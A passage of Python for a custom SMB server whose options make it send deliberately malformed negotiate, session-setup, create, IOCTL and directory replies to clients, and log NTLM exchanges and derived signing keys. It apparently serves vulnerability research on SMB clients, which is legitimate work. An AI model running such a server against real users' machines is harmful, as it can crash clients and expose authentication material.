    ap.add_argument("--query-dir-mode", choices=["no-more", "dot-once", "dot-always"], default="no-more")
    ap.add_argument("--query-dir-pattern", choices=["any", "wildcard"], default="any")
    ap.add_argument("--query-dir-miss-status", default="0x80000006")
    ap.add_argument("--query-dir-appledouble-miss", action="store_true")
    ap.add_argument("--query-dir-appledouble-empty", action="store_true")
    ap.add_argument("--query-dir-miss-names", default="")
    ap.add_argument(
        "--query-dir-miss-stops-compound",
        action="store_true",
        help="Stop replying to later requests in the same compound after a QueryDirectory miss.",
    )
    ap.add_argument(
        "--query-dir-match-response-limit",
        type=int,
        default=0,
        help="Maximum matched QueryDirectory success replies; 0 means unlimited.",
    )
    args = ap.parse_args()
    global SMB2_CREDIT_RESPONSE
    SMB2_CREDIT_RESPONSE = max(1, min(args.credit_response, 8192))

    statuses = {
        "more": STATUS_MORE_PROCESSING_REQUIRED,
        "success": STATUS_SUCCESS,
        "logon-failure": STATUS_LOGON_FAILURE,
    }
    dialect = int(args.dialect, 0)
    smb1_dialect = int(args.smb1_dialect, 0)
    security_mode = int(args.security_mode, 0)
    capabilities = int(args.capabilities, 0)
    neg_blob = blob_from_arg(args.negotiate_blob)
    neg_blob_alt = blob_from_arg(args.negotiate_blob_alt) if args.negotiate_blob_alt else None
    negotiate_trailer = (
        binascii.unhexlify(args.negotiate_trailer_hex.replace(":", "").replace(" ", ""))
        if args.negotiate_trailer_hex
        else b""
    )
    sess_blob = blob_from_arg(args.session_blob)
    sess_blob_seq = [blob_from_arg(part.strip()) for part in args.session_blob_seq.split(",") if part.strip()]
    ntlm_challenge_blob = blob_from_arg(args.ntlm_challenge_blob) if args.ntlm_challenge_blob else None
    ntlm_challenge_blob_alt = blob_from_arg(args.ntlm_challenge_blob_alt) if args.ntlm_challenge_blob_alt else None
    ntlm_challenge_counts = {
        int(item.strip(), 0)
        for item in args.ntlm_challenge_counts.split(",")
        if item.strip()
    }
    ntlm_success_blob = blob_from_arg(args.ntlm_success_blob)
    ntlm_success_blob_alt = blob_from_arg(args.ntlm_success_blob_alt) if args.ntlm_success_blob_alt else None
    primary_signing = {"name": "", "key": None, "alg": "cmac", "candidates": []}
    primary_signing_lock = threading.Lock()
    include_contexts = not args.no_negotiate_contexts
    ntlm_flags = int(args.ntlm_flags, 0)
    session_flags = int(args.session_flags, 0)
    short_session_declared_len = int(args.short_session_declared_len, 0)
    session_trailer = (
        binascii.unhexlify(args.session_trailer_hex.replace(":", "").replace(" ", ""))
        if args.session_trailer_hex
        else b""
    )
    session_post_nbt_trailer = (
        binascii.unhexlify(args.session_post_nbt_trailer_hex.replace(":", "").replace(" ", ""))
        if args.session_post_nbt_trailer_hex
        else b""
    )
    ntlm_challenge_trailer = (
        binascii.unhexlify(args.ntlm_challenge_trailer_hex.replace(":", "").replace(" ", ""))
        if args.ntlm_challenge_trailer_hex
        else b""
    )
    short_query_dir_declared_len = int(args.short_query_dir_declared_len, 0)
    query_dir_declared_len = int(args.query_dir_declared_len, 0) if args.query_dir_declared_len else None
    query_dir_entry_count = max(1, min(args.query_dir_entry_count, 2))
    query_dir_next_offset = int(args.query_dir_next_offset, 0)
    query_dir_second_next_offset = int(args.query_dir_second_next_offset, 0)
    query_dir_actual_len = int(args.query_dir_actual_len, 0)
    query_dir_second_actual_len = int(args.query_dir_second_actual_len, 0)
    query_dir_miss_status = int(args.query_dir_miss_status, 0)
    query_dir_file_name_len = int(args.query_dir_file_name_len, 0) if args.query_dir_file_name_len else None
    query_dir_second_file_name_len = (
        int(args.query_dir_second_file_name_len, 0) if args.query_dir_second_file_name_len else None
    )
    aapl_reply_bitmap = int(args.aapl_reply_bitmap, 0)
    aapl_server_caps = int(args.aapl_server_caps, 0)
    aapl_volume_caps = int(args.aapl_volume_caps, 0)
    server_interface_next_offset = int(args.server_interface_next_offset, 0)
    server_interface_last_next_offset = int(args.server_interface_last_next_offset, 0)
    server_interface_pokes = parse_payload_pokes(args.server_interface_poke)
    generic_ioctl_codes = {
        int(part.strip(), 0)
        for part in args.ioctl_data_code.split(",")
        if part.strip()
    }
    generic_ioctl_data = blob_from_arg(args.ioctl_data_blob) if args.ioctl_data_blob else b""
    ioctl_data_map = parse_ioctl_data_map(args.ioctl_data_map)
    ioctl_data_seq = parse_blob_seq_map(args.ioctl_data_seq, "ioctl-data-seq")
    ioctl_response_ctl_code = int(args.ioctl_response_ctl_code, 0) if args.ioctl_response_ctl_code else None
    ioctl_response_ctl_map = parse_u32_map(args.ioctl_response_ctl_map, "ioctl-response-ctl-map")
    ioctl_response_ctl_seq = parse_u32_seq_map(args.ioctl_response_ctl_seq, "ioctl-response-ctl-seq")
    ioctl_status_map = parse_u32_map(args.ioctl_status_map, "ioctl-status-map")
    ioctl_status_seq = parse_u32_seq_map(args.ioctl_status_seq, "ioctl-status-seq")
    ioctl_delay_seq = parse_float_seq_map(args.ioctl_delay_seq, "ioctl-delay-seq")
    ioctl_trigger_udp_seq = parse_u32_seq_map(
        args.ioctl_trigger_udp_seq,
        "ioctl-trigger-udp-seq",
    )
    ioctl_trigger_udp_payload = blob_from_arg(args.ioctl_trigger_udp_payload)
    ioctl_output_offset = int(args.ioctl_output_offset, 0) if args.ioctl_output_offset else None
    ioctl_output_offset_map = parse_u32_map(args.ioctl_output_offset_map, "ioctl-output-offset-map")
    ioctl_output_count = int(args.ioctl_output_count, 0) if args.ioctl_output_count else None
    ioctl_output_count_map = parse_u32_map(args.ioctl_output_count_map, "ioctl-output-count-map")
    ioctl_output_count_seq = parse_u32_seq_map(args.ioctl_output_count_seq, "ioctl-output-count-seq")
    ioctl_output_pad_byte = int(args.ioctl_output_pad_byte, 0)
    ioctl_output_pad_prefix_map = parse_blob_map(
        args.ioctl_output_pad_prefix_map,
        "ioctl-output-pad-prefix-map",
    )
    nonroot_file_size = int(args.nonroot_file_size, 0)
    nonroot_file_attrs = int(args.nonroot_file_attrs, 0)

    def serve_connection(conn, addr, conn_idx):
        conn.settimeout(args.timeout)
        print(f"[*] accepted[{conn_idx}] {addr[0]}:{addr[1]}", flush=True)

        session_id = 0x4F524E4941 + conn_idx
        tree_id = 1
        file_id = struct.pack("<QQ", 1, 1)
        signing_key = None
        signing_alg = "cmac"
        signing_key_name = ""
        signing_key_candidates = []
        preauth_hash = b"\x00" * 64
        pending_smb311_session_keys = None
        ntlm_type1 = b""
        ntlm_type2 = b""
        session_setup_count = 0
        create_count = 0
        ioctl_count_by_code = {}
        query_info_count = 0
        query_dir_count = 0
        query_dir_match_count = 0
        query_dir_miss_names = {
            item for item in (name.strip() for name in args.query_dir_miss_names.split(",")) if item
        }
        next_file_id = 2
        file_meta_by_id = {
            file_id.hex(): {"name": "", "size": 0, "attrs": 0x10},
        }
        command_counts = {}
        def trailer_for_negotiate():
            if (
                negotiate_trailer
                and conn_idx >= args.negotiate_trailer_conn_min
                and (
                    args.negotiate_trailer_conn_max < 0
                    or conn_idx <= args.negotiate_trailer_conn_max
                )
            ):
                return negotiate_trailer
            return b""

        def blob_for_negotiate():
            if (
                neg_blob_alt is not None
                and conn_idx >= args.negotiate_blob_alt_conn_min
                and (
                    args.negotiate_blob_alt_conn_max < 0
                    or conn_idx <= args.negotiate_blob_alt_conn_max
                )
            ):
                return neg_blob_alt
            return neg_blob

        try:
            for idx in range(64):
                try:
                    payload = recv_nbt(conn)
                except (EOFError, TimeoutError, socket.timeout) as e:
                    print(f"[*] conn[{conn_idx}] recv stop: {e}", flush=True)
                    break
                print(f"[*] conn[{conn_idx}] rx[{idx}] len={len(payload)} head={payload[:96].hex()}", flush=True)
                sig = verify_smb3_signature(payload, signing_key, signing_alg)
                if sig is None and dialect >= 0x0300:
                    with primary_signing_lock:
                        primary_key = primary_signing["key"]
                        primary_alg = primary_signing["alg"]
                        primary_name = primary_signing["name"]
                        primary_candidates = list(primary_signing["candidates"])
                    primary_sig = verify_smb3_signature(payload, primary_key, primary_alg)
                    if primary_sig is not None:
                        ok, expected, actual = primary_sig
                        print(
                            f"[*] conn[{conn_idx}] smb3 primary client signature ok={ok} "
                            f"key={primary_name}:{primary_alg} expected={expected} actual={actual}",
                            flush=True,
                        )
                        if ok and not signing_key:
                            signing_key = primary_key
                            signing_alg = primary_alg
                            signing_key_name = primary_name
                            sig = primary_sig
                        elif not ok:
                            for cand_name, cand_key, cand_alg in primary_candidates:
                                cand_sig = verify_smb3_signature(payload, cand_key, cand_alg)
                                if cand_sig and cand_sig[0]:
                                    signing_key = cand_key
                                    signing_alg = cand_alg
                                    signing_key_name = cand_name
                                    sig = cand_sig
                                    with primary_signing_lock:
                                        primary_signing["name"] = cand_name
                                        primary_signing["key"] = cand_key
                                        primary_signing["alg"] = cand_alg
                                    print(
                                        f"[*] conn[{conn_idx}] smb3 primary candidate signature matched "
                                        f"key={cand_name}:{cand_alg}",
                                        flush=True,
                                    )
                                    break
                            if sig is None:
                                for cand_name, cand_key, cand_alg in primary_candidates:
                                    cand_modes = verify_smb3_signature_modes(payload, cand_key, cand_alg)
                                    good_mode = next((mode for mode in cand_modes if mode[1]), None)
                                    if good_mode:
                                        signing_key = cand_key
                                        signing_alg = cand_alg
                                        signing_key_name = cand_name
                                        sig = (True, good_mode[2], good_mode[3])
                                        with primary_signing_lock:
                                            primary_signing["name"] = cand_name
                                            primary_signing["key"] = cand_key
                                            primary_signing["alg"] = cand_alg
                                        print(
                                            f"[*] conn[{conn_idx}] smb3 primary candidate signature matched "
                                            f"key={cand_name}:{cand_alg} mode={good_mode[0]}",
                                            flush=True,
                                        )
                                        break
                            if sig is None:
                                print(
                                    f"[*] conn[{conn_idx}] smb3 no primary signing candidate matched signed request",
                                    flush=True,
                                )
                                print(
                                    f"[*] conn[{conn_idx}] smb3 unmatched signed payload full={payload.hex()}",
                                    flush=True,
                                )
                if sig is not None:
                    ok, expected, actual = sig
                    print(
                        f"[*] conn[{conn_idx}] smb3 client signature ok={ok} "
                        f"expected={expected} actual={actual}",
                        flush=True,
                    )
                    if not ok:
                        print(
                            f"[*] conn[{conn_idx}] smb3 signed payload full={payload.hex()}",
                            flush=True,
                        )
                        for cand_name, cand_key, cand_alg in signing_key_candidates:
                            cand_modes = verify_smb3_signature_modes(payload, cand_key, cand_alg)
                            good_mode = next((mode for mode in cand_modes if mode[1]), None)
                            if good_mode:
                                signing_key = cand_key
                                signing_alg = cand_alg
                                signing_key_name = cand_name
                                print(
                                    f"[*] conn[{conn_idx}] smb3 switched signing key candidate={cand_name}:{cand_alg} mode={good_mode[0]}",
                                    flush=True,
                                )
                                break
                if payload.startswith(b"\xffSMB"):
                    print(f"[*] conn[{conn_idx}] smb1 dialects={parse_smb1_dialects(payload)}", flush=True)
                    if args.force_smb1:
                        send_nbt(conn, smb1_negotiate_response())
                        print(f"[*] conn[{conn_idx}] tx smb1 negotiate response", flush=True)
                    else:
                        negotiate_response_trailer = trailer_for_negotiate()
                        send_nbt(
                            conn,
                            negotiate_response(0, smb1_dialect, security_mode,
                                               blob_for_negotiate(), capabilities, False)
                            + negotiate_response_trailer,
                        )
                        print(
                            f"[*] conn[{conn_idx}] tx smb2 negotiate response dialect={smb1_dialect:#x} "
                            f"trailer_len={len(negotiate_response_trailer)}",
                            flush=True,
                        )
                    continue

                messages = split_smb2_messages(payload)
                if not messages:
                    print(f"[!] conn[{conn_idx}] unknown packet", flush=True)
                    break
                if len(messages) > 1:
                    print(f"[*] conn[{conn_idx}] compound messages={len(messages)}", flush=True)

                responses = []
                delay_before_send = 0.0
                post_nbt_trailer = b""
                stop_after_response = False
                for subidx, message in enumerate(messages):
                    hdr = parse_smb2_header(message)
                    if not hdr:
                        print(f"[!] conn[{conn_idx}] unknown compound part {subidx}", flush=True)
                        continue
                    command_counts[hdr["command"]] = command_counts.get(hdr["command"], 0) + 1
                    print(
                        f"[*] conn[{conn_idx}] smb2[{subidx}] command={hdr['command']} msg={hdr['message_id']} "
                        f"flags={hdr['flags']:#x} sess={hdr['session_id']:#x} tree={hdr['tree_id']:#x} "
                        f"next={hdr['next_command']:#x}",
                        flush=True,
                    )
                    if dialect == 0x0311 and hdr["command"] in (SMB2_NEGOTIATE, SMB2_SESSION_SETUP):
                        preauth_hash = smb311_preauth_update(preauth_hash, message)
                        print(
                            f"[*] conn[{conn_idx}] smb311 preauth rx command={hdr['command']} hash={preauth_hash.hex()}",
                            flush=True,
                        )

                    if hdr["command"] == SMB2_NEGOTIATE:
                        req = parse_smb2_negotiate_request(message)
                        if req:
                            dialect_text = ",".join(f"{d:#06x}" for d in req["dialects"])
                            context_text = ",".join(
                                f"{c['type']}:{c['data_len']}:{c['head']}" for c in req["contexts"]
                            ) or "none"
                            print(
                                "[*] negotiate "
                                f"dialects=[{dialect_text}] sec={req['security_mode']:#x} "
                                f"caps={req['capabilities']:#x} contexts={req['context_count']}:{context_text}",
                                flush=True,
                            )
                        negotiate_response_trailer = trailer_for_negotiate()
                        responses.append(
                            negotiate_response(
                                hdr["message_id"],
                                dialect,
                                security_mode,
                                blob_for_negotiate(),
                                capabilities,
                                include_contexts,
                            )
                            + negotiate_response_trailer
                        )
                        print(
                            f"[*] conn[{conn_idx}] tx smb2 negotiate response dialect={dialect:#x} "
                            f"contexts={'yes' if include_contexts and dialect == 0x0311 else 'no'} "
                            f"trailer_len={len(negotiate_response_trailer)}",
                            flush=True,
                        )
                    elif hdr["command"] == SMB2_SESSION_SETUP:
                        session_setup_count += 1
                        session = parse_session_setup(message)
                        blob = session["blob"]
                        print(
                            f"[*] conn[{conn_idx}] session setup "
                            f"count={session_setup_count} msg_len={len(message)} "
                            f"struct={session['struct_size']} flags={session['flags']:#x} "
                            f"sec_mode={session['security_mode']:#x} caps={session['capabilities']:#x} "
                            f"channel={session['channel']:#x} sec_off={session['sec_off']} "
                            f"sec_len={session['sec_len']} avail={session['available']} "
                            f"prev_sid={session['prev_session_id']:#x}",
                            flush=True,
                        )
                        print(
                            f"[*] conn[{conn_idx}] session blob len={len(blob)} {hex_preview(blob)}",
                            flush=True,
                        )
                        print(f"[*] conn[{conn_idx}] {describe_scan('session_blob', blob)}", flush=True)
                        print(
                            f"[*] conn[{conn_idx}] {describe_scan('session_payload', message)}",
                            flush=True,
                        )
                        if args.session_status == "ntlm" and (
                            session_setup_count == 1
                            or session_setup_count in ntlm_challenge_counts
                        ):
                            out_status = STATUS_MORE_PROCESSING_REQUIRED
                            ntlm_type1 = extract_ntlm_message(blob)
                            out_blob = (
                                ntlm_challenge_blob_alt
                                if ntlm_challenge_blob_alt is not None
                                and conn_idx >= args.ntlm_challenge_blob_conn_min
                                else ntlm_challenge_blob
                            )
                            if out_blob is None:
                                ntlm_type2 = ntlm_challenge(
                                    ntlm_flags,
                                    args.ntlm_target_info,
                                    args.ntlm_av_target_name,
                                )
                                out_blob = spnego_ntlm_challenge(
                                    ntlm_flags,
                                    target_info_mode=args.ntlm_target_info,
                                    av_target_name=args.ntlm_av_target_name,
                                )
                                out_label = "ntlm-challenge"
                            else:
                                ntlm_type2 = extract_ntlm_message(out_blob) or ntlm_challenge(ntlm_flags)
                                out_label = "ntlm-challenge-override"
                        elif args.session_status == "ntlm":
                            ntlm_type3 = extract_ntlm_message(blob)
                            print(
                                f"[*] conn[{conn_idx}] NTLM raw type1={ntlm_type1.hex()} "
                                f"type2={ntlm_type2.hex()} type3={ntlm_type3.hex()}",
                                flush=True,
                            )
                            session_keys = ntlmv2_session_keys_from_type3(blob, args.ntlm_password, b"SKYNECP123")
                            if session_keys:
                                log_ntlm_mic_candidates(
                                    ntlm_type1,
                                    ntlm_type2,
                                    ntlm_type3,
                                    session_keys,
                                    conn_idx,
                                )
                                if dialect == 0x0311:
                                    pending_smb311_session_keys = session_keys
                                    signing_key_candidates = []
                                else:
                                    signing_key_candidates = smb3_signing_key_candidates(session_keys, dialect)
                                for key_name, candidate, candidate_alg in signing_key_candidates:
                                    print(
                                        f"[*] SMB3 signing key {key_name}:{candidate_alg}={candidate.hex()}",
                                        flush=True,
                                    )
                                selected = select_signing_key(signing_key_candidates, args.signing_key_filter)
                                if selected:
                                    signing_key_name, signing_key, signing_alg = selected
                                    print(
                                        f"[*] conn[{conn_idx}] SMB3 selected signing key {signing_key_name}:{signing_alg}",
                                        flush=True,
                                    )
                                    if conn_idx == 0:
                                        with primary_signing_lock:
                                            primary_signing["name"] = signing_key_name
                                            primary_signing["key"] = signing_key
                                            primary_signing["alg"] = signing_alg
                                            primary_signing["candidates"] = list(signing_key_candidates)
                                elif args.signing_key_filter:
                                    print(
                                        f"[*] conn[{conn_idx}] SMB3 no signing key matched filter={args.signing_key_filter!r}",
                                        flush=True,
                                    )
                            alt_final = (
                                args.ntlm_final_status_alt
                                if args.ntlm_final_status_alt
                                and conn_idx >= args.ntlm_success_blob_conn_min
                                else ""
                            )
                            out_status = statuses[alt_final] if alt_final else STATUS_SUCCESS
                            out_blob = (
                                ntlm_success_blob_alt
                                if ntlm_success_blob_alt is not None
                                and conn_idx >= args.ntlm_success_blob_conn_min
                                else ntlm_success_blob
                            )
                            out_label = f"ntlm-{alt_final}" if alt_final else "ntlm-success"
                        else:
                            out_status = statuses[args.session_status]
                            out_blob = sess_blob_seq[min(session_setup_count - 1, len(sess_blob_seq) - 1)] if sess_blob_seq else sess_blob
                            out_label = args.session_status
                        out_flags = session_flags if out_status == STATUS_SUCCESS else 0
                        sess_struct_size = (
                            7
                            if args.bad_session_struct_after >= 0
                            and session_setup_count > args.bad_session_struct_after
                            and conn_idx >= args.bad_session_struct_conn_min
                            else 9
                        )
                        declared_blob_len = (
                            short_session_declared_len
                            if args.short_session_blob_after >= 0
                            and session_setup_count > args.short_session_blob_after
                            and conn_idx >= args.short_session_blob_conn_min
                            and (
                                args.short_session_blob_conn_max < 0
                                or conn_idx <= args.short_session_blob_conn_max
                            )
                            and (
                                args.short_session_blob_count_max < 0
                                or session_setup_count <= args.short_session_blob_count_max
                            )
                            else None
                        )
                        response_trailer = session_trailer if declared_blob_len is not None else b""
                        if declared_blob_len is not None:
                            post_nbt_trailer += session_post_nbt_trailer
                        if (
                            ntlm_challenge_trailer
                            and args.session_status == "ntlm"
                            and session_setup_count == 1
                            and conn_idx >= args.ntlm_challenge_trailer_conn_min
                            and (
                                args.ntlm_challenge_trailer_conn_max < 0
                                or conn_idx <= args.ntlm_challenge_trailer_conn_max
                            )
                        ):
                            response_trailer += ntlm_challenge_trailer
                        response_session_id = (
                            hdr["session_id"]
                            if (session["flags"] & 0x1) and hdr["session_id"]
                            else session_id
                        )
                        responses.append(
                            session_setup_response(
                                hdr["message_id"],
                                response_session_id,
                                out_status,
                                out_blob,
                                flags=out_flags,
                                struct_size=sess_struct_size,
                                declared_blob_len=declared_blob_len,
                                trailer=response_trailer,
                            )
                        )
                        print(
                            f"[*] conn[{conn_idx}] tx session status={out_label} "
                            f"blob_len={len(out_blob)} declared_len="
                            f"{declared_blob_len if declared_blob_len is not None else len(out_blob)} "
                            f"trailer_len={len(response_trailer)} "
                            f"post_nbt_trailer_len={len(session_post_nbt_trailer) if declared_blob_len is not None else 0} "
                            f"struct_size={sess_struct_size} "
                            f"response_sid={response_session_id:#x}",
                            flush=True,
                        )
                        if (
                            args.delay_session_response_after >= 0
                            and session_setup_count > args.delay_session_response_after
                            and conn_idx >= args.delay_session_response_conn_min
                            and (
                                args.delay_session_response_conn_max < 0
                                or conn_idx <= args.delay_session_response_conn_max
                            )
                            and args.delay_session_response_seconds > 0
                        ):
                            delay_before_send = max(
                                delay_before_send,
                                args.delay_session_response_seconds,
                            )
                        stop_after_response = args.session_status != "more" and args.session_status != "ntlm"
                    elif hdr["command"] == SMB2_TREE_CONNECT:
                        path = parse_tree_connect_path(message)
                        print(f"[*] conn[{conn_idx}] tree path={path!r}", flush=True)
                        responses.append(tree_connect_response(hdr["message_id"], hdr["session_id"] or session_id, tree_id))
                        print(f"[*] conn[{conn_idx}] tx tree_connect tree_id={tree_id}", flush=True)
                    elif hdr["command"] == SMB2_LOGOFF:
                        responses.append(logoff_response(hdr["message_id"], hdr["session_id"]))
                        print(f"[*] conn[{conn_idx}] tx logoff", flush=True)
                    elif hdr["command"] == SMB2_TREE_DISCONNECT:
                        responses.append(tree_disconnect_response(hdr["message_id"], hdr["session_id"], hdr["tree_id"]))
                        print(f"[*] conn[{conn_idx}] tx tree_disconnect", flush=True)
                    elif hdr["command"] == SMB2_CREATE:
                        create_count += 1
                        create = parse_create_request(message)
                        root_like = create["name"] in ("", "\\", "/")
                        copyfile_empty_file_open = root_like and create.get("desired_access") in (0x80, 0x89)
                        response_file_id = file_id
                        response_file_size = 0
                        response_file_attrs = 0x10
                        if args.increment_file_ids and (not root_like or copyfile_empty_file_open):
                            response_file_id = struct.pack("<QQ", next_file_id, next_file_id)
                            next_file_id += 1
                            response_file_size = nonroot_file_size
                            response_file_attrs = nonroot_file_attrs
                        file_meta_by_id[response_file_id.hex()] = {
                            "name": create["name"],
                            "size": response_file_size,
                            "attrs": response_file_attrs,
                        }
                        bad_mxac = args.bad_mxac_after >= 0 and create_count > args.bad_mxac_after
                        ctx_text = ",".join(
                            f"{c['name'] or c['name_hex']}:len={c['data_len']}:head={c['data_head']}"
                            for c in create["contexts"]
                        ) or "none"
                        print(
                            f"[*] conn[{conn_idx}] create name={create['name']!r} "
                            f"oplock={create['oplock']:#x} access={create['desired_access']:#x} "
                            f"attrs={create['file_attrs']:#x} share={create['share_access']:#x} "
                            f"disp={create['disposition']:#x} opts={create['options']:#x} "
                            f"contexts={len(create['contexts'])}:{ctx_text}",
                            flush=True,
                        )
                        responses.append(
                            create_response(
                                hdr["message_id"],
                                hdr["session_id"],
                                hdr["tree_id"],
                                response_file_id,
                                create["contexts"],
                                bad_mxac,
                                aapl_reply_bitmap,
                                aapl_server_caps,
                                aapl_volume_caps,
                                response_file_size,
                                response_file_attrs,
                            )
                        )
                        print(
                            f"[*] conn[{conn_idx}] tx create file_id={response_file_id.hex()} "
                            f"size={response_file_size} attrs={response_file_attrs:#x} "
                            f"bad_mxac={'yes' if bad_mxac else 'no'}",
                            flush=True,
                        )
                    elif hdr["command"] == SMB2_QUERY_INFO:
                        query_info_count += 1
                        qi = parse_query_info(message)
                        qi_struct_size = 7 if args.bad_query_info_struct_after >= 0 and query_info_count > args.bad_query_info_struct_after else 9
                        meta = file_meta_by_id.get(qi["file_id"], {"name": "", "size": 0, "attrs": 0x10})
                        print(
                            f"[*] conn[{conn_idx}] query_info type={qi['info_type']} class={qi['info_class']} "
                            f"out={qi['output_len']} add={qi['additional']:#x} flags={qi['flags']:#x} "
                            f"file_id={qi['file_id']} meta_name={meta['name']!r} "
                            f"meta_size={meta['size']} meta_attrs={meta['attrs']:#x}",
                            flush=True,
                        )
                        responses.append(
                            query_info_response(
                                hdr["message_id"],
                                hdr["session_id"],
                                hdr["tree_id"],
                                qi["info_type"],
                                qi["info_class"],
                                struct_size=qi_struct_size,
                                file_size=meta["size"],
                                file_attrs=meta["attrs"],
                            )
                        )
                        print(f"[*] conn[{conn_idx}] tx query_info struct_size={qi_struct_size}", flush=True)
                    elif hdr["command"] == SMB2_CLOSE:
                        responses.append(close_response(hdr["message_id"], hdr["session_id"], hdr["tree_id"]))
                        print(f"[*] conn[{conn_idx}] tx close", flush=True)
                    elif hdr["command"] == SMB2_SET_INFO:
                        responses.append(set_info_response(hdr["message_id"], hdr["session_id"], hdr["tree_id"]))
                        print(f"[*] conn[{conn_idx}] tx set_info", flush=True)
                    elif hdr["command"] == SMB2_IOCTL:
                        ioctl = parse_ioctl(message)
                        ioctl_key = ioctl["ctl_code"] & 0xFFFFFFFF
                        ioctl_index = ioctl_count_by_code.get(ioctl_key, 0)
                        ioctl_count_by_code[ioctl_key] = ioctl_index + 1
                        base_response_ctl_code = ioctl_response_ctl_map.get(ioctl_key, ioctl_response_ctl_code)
                        response_ctl_code = seq_value(
                            ioctl_response_ctl_seq,
                            ioctl_key,
                            ioctl_index,
                            base_response_ctl_code,
                        )
                        response_status = seq_value(
                            ioctl_status_seq,
                            ioctl_key,
                            ioctl_index,
                            ioctl_status_map.get(ioctl_key, STATUS_SUCCESS),
                        )
                        response_data_override = seq_value(
                            ioctl_data_seq,
                            ioctl_key,
                            ioctl_index,
                            None,
                        )
                        response_output_count_override = seq_value(
                            ioctl_output_count_seq,
                            ioctl_key,
                            ioctl_index,
                            None,
                        )
                        trigger_udp_port = seq_value(
                            ioctl_trigger_udp_seq,
                            ioctl_key,
                            ioctl_index,
                            0,
                        )
                        resp_data, resp_output_offset, resp_output_count, resp_pad = resolve_ioctl_response_layout(
                            ioctl["ctl_code"],
                            dialect,
                            security_mode,
                            capabilities,
                            port=args.port,
                            interface_count=args.server_interface_count,
                            interface_dup_addr=not (
                                args.server_interface_distinct_addr
                                or args.server_interface_inc_ip
                            ),
                            interface_inc_ip=(
                                args.server_interface_distinct_addr
                                or args.server_interface_inc_ip
                            ),
                            interface_next_offset=server_interface_next_offset,
                            interface_last_next_offset=server_interface_last_next_offset,
                            interface_pokes=server_interface_pokes,
                            generic_ioctl_codes=generic_ioctl_codes,
                            generic_ioctl_data=generic_ioctl_data,
                            ioctl_data_map=ioctl_data_map,
                            ioctl_data_override=response_data_override,
                            ioctl_output_offset=ioctl_output_offset,
                            ioctl_output_offset_map=ioctl_output_offset_map,
                            ioctl_output_count=ioctl_output_count,
                            ioctl_output_count_map=ioctl_output_count_map,
                            ioctl_output_count_override=response_output_count_override,
                            ioctl_output_pad_byte=ioctl_output_pad_byte,
                            ioctl_output_pad_prefix_map=ioctl_output_pad_prefix_map,
                        )
                        print(
                            f"[*] conn[{conn_idx}] ioctl ctl={ioctl['ctl_code']:#x} "
                            f"in={ioctl['input_count']} out={ioctl['output_count']} "
                            f"max_out={ioctl.get('max_output', 0)} flags={ioctl['flags']:#x} "
                            f"input={ioctl['input_data'].hex()}",
                            flush=True,
                        )
                        if (
                            ioctl["ctl_code"] == FSCTL_QUERY_NETWORK_INTERFACE_INFO
                            and args.delay_query_interface_seconds > 0
                        ):
                            print(
                                "[*] delaying FSCTL_QUERY_NETWORK_INTERFACE_INFO "
                                f"response by {args.delay_query_interface_seconds:.3f}s",
                                flush=True,
                            )
                            time.sleep(args.delay_query_interface_seconds)
                        if trigger_udp_port:
                            send_udp_trigger(
                                addr[0],
                                trigger_udp_port,
                                ioctl_trigger_udp_payload,
                                f"ctl={ioctl_key:#x}/occ={ioctl_index}",
                            )
                        response_delay = seq_value(ioctl_delay_seq, ioctl_key, ioctl_index, 0.0)
                        if response_delay > 0:
                            print(
                                f"[*] delaying ioctl ctl={ioctl_key:#x} occurrence={ioctl_index} "
                                f"response by {response_delay:.3f}s",
                                flush=True,
                            )
                            time.sleep(response_delay)
                        responses.append(
                            ioctl_response(
                                hdr["message_id"],
                                hdr["session_id"],
                                hdr["tree_id"],
                                ioctl["ctl_code"],
                                ioctl["file_id"],
                                dialect,
                                security_mode,
                                capabilities,
                                args.port,
                                args.server_interface_count,
                                not (
                                    args.server_interface_distinct_addr
                                    or args.server_interface_inc_ip
                                ),
                                args.server_interface_distinct_addr
                                or args.server_interface_inc_ip,
                                server_interface_next_offset,
                                server_interface_last_next_offset,
                                server_interface_pokes,
                                generic_ioctl_codes,
                                generic_ioctl_data,
                                ioctl_data_map,
                                response_data_override,
                                response_ctl_code,
                                ioctl_output_offset,
                                ioctl_output_offset_map,
                                ioctl_output_count,
                                ioctl_output_count_map,
                                response_output_count_override,
                                ioctl_output_pad_byte,
                                ioctl_output_pad_prefix_map,
                                status=response_status,
                            )
                        )
                        if response_ctl_code is None:
                            print(
                                f"[*] conn[{conn_idx}] tx ioctl out_off={resp_output_offset} "
                                f"out_cnt={resp_output_count} status={response_status:#x} "
                                f"data_len={len(resp_data)} "
                                f"pad_len={len(resp_pad)}",
                                flush=True,
                            )
                        else:
                            print(
                                f"[*] conn[{conn_idx}] tx ioctl resp_ctl={response_ctl_code:#x} "
                                f"out_off={resp_output_offset} out_cnt={resp_output_count} "
                                f"status={response_status:#x} "
                                f"data_len={len(resp_data)} pad_len={len(resp_pad)}",
                                flush=True,
                            )
                    elif hdr["command"] == SMB2_ECHO:
                        responses.append(echo_response(hdr["message_id"], hdr["session_id"]))
                        print(f"[*] conn[{conn_idx}] tx echo", flush=True)
                    elif hdr["command"] == SMB2_QUERY_DIRECTORY:
                        query_dir_count += 1
                        qd = parse_query_directory(message)
                        qd_struct_size = 7 if args.bad_query_dir_struct_after >= 0 and query_dir_count > args.bad_query_dir_struct_after else 9
                        qd_declared_len = (
                            short_query_dir_declared_len
                            if args.short_query_dir_after >= 0 and query_dir_count > args.short_query_dir_after
                            else query_dir_declared_len
                        )
                        qd_data_override = b"" if qd_declared_len is not None else None
                        if args.short_query_dir_after < 0 or query_dir_count <= args.short_query_dir_after:
                            qd_data_override = None
                        print(
                            f"[*] conn[{conn_idx}] query_directory class={qd['class']} "
                            f"flags={qd['flags']:#x} out={qd['output_len']} "
                            f"name_off={qd['name_off']} name_len={qd['name_len']} "
                            f"name_raw={qd['name_raw'].hex()} pattern={qd['pattern']!r}",
                            flush=True,
                        )
                        pattern_ok = args.query_dir_pattern == "any" or qd["pattern"] == "*"
                        within_match_limit = (
                            args.query_dir_match_response_limit <= 0
                            or query_dir_match_count < args.query_dir_match_response_limit
                        )
                        should_emit_dir = pattern_ok and within_match_limit and (
                            args.query_dir_mode == "dot-always"
                            or (args.query_dir_mode == "dot-once" and query_dir_match_count == 0)
                        )
                        should_emit_empty = args.query_dir_appledouble_empty and qd["pattern"].startswith("._")
                        if args.query_dir_appledouble_miss and qd["pattern"].startswith("._"):
                            should_emit_dir = False
                        if qd["pattern"] in query_dir_miss_names:
                            should_emit_dir = False
                        if should_emit_empty:
                            responses.append(
                                query_directory_response(
                                    hdr["message_id"],
